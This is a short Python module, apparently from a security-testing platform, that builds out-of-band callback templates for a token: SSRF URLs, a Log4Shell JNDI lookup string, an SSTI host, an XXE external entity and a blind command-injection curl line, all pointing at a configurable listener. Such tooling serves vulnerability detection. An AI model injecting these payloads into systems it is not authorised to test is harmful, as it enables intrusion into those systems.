"""P6 OOB：注入模板生成（与 FastAPI 解耦，工具层也直接复用）。"""
from __future__ import annotations

import os
from typing import Any


def base_url() -> str:
    return os.getenv("OOB_BASE_URL", "http://ai-platform:8100").rstrip("/")


def public_base_url() -> str:
    """给"从外部注入的 payload"用：优先 OOB_PUBLIC_URL，其次容器内地址。"""
    return (os.getenv("OOB_PUBLIC_URL") or base_url()).rstrip("/")


def domain() -> str:
    return os.getenv("OOB_DOMAIN", "oob.local").strip(".")


def templates(token: str) -> dict[str, Any]:
    base = public_base_url()
    host = domain()
    http_url = f"{base}/oob/http/{token}"
    return {
        "token": token,
        "http": http_url,
        "http_raw": f"{base}/oob/http/{token}/probe",
        "dns": f"{token}.{host}",
        "payloads": {
            "ssrf_url": http_url,
            "ssrf_no_scheme": http_url.replace("http://", "").replace("https://", ""),
            "log4j": "${jndi:ldap://" + f"{token}.{host}" + "/a}",
            "ssti_host": f"{token}.{host}",
            "xxe_external_entity": f'<!ENTITY x SYSTEM "{http_url}">',
            "blind_rce_curl": f"curl -s {http_url} >/dev/null",
        },
    }
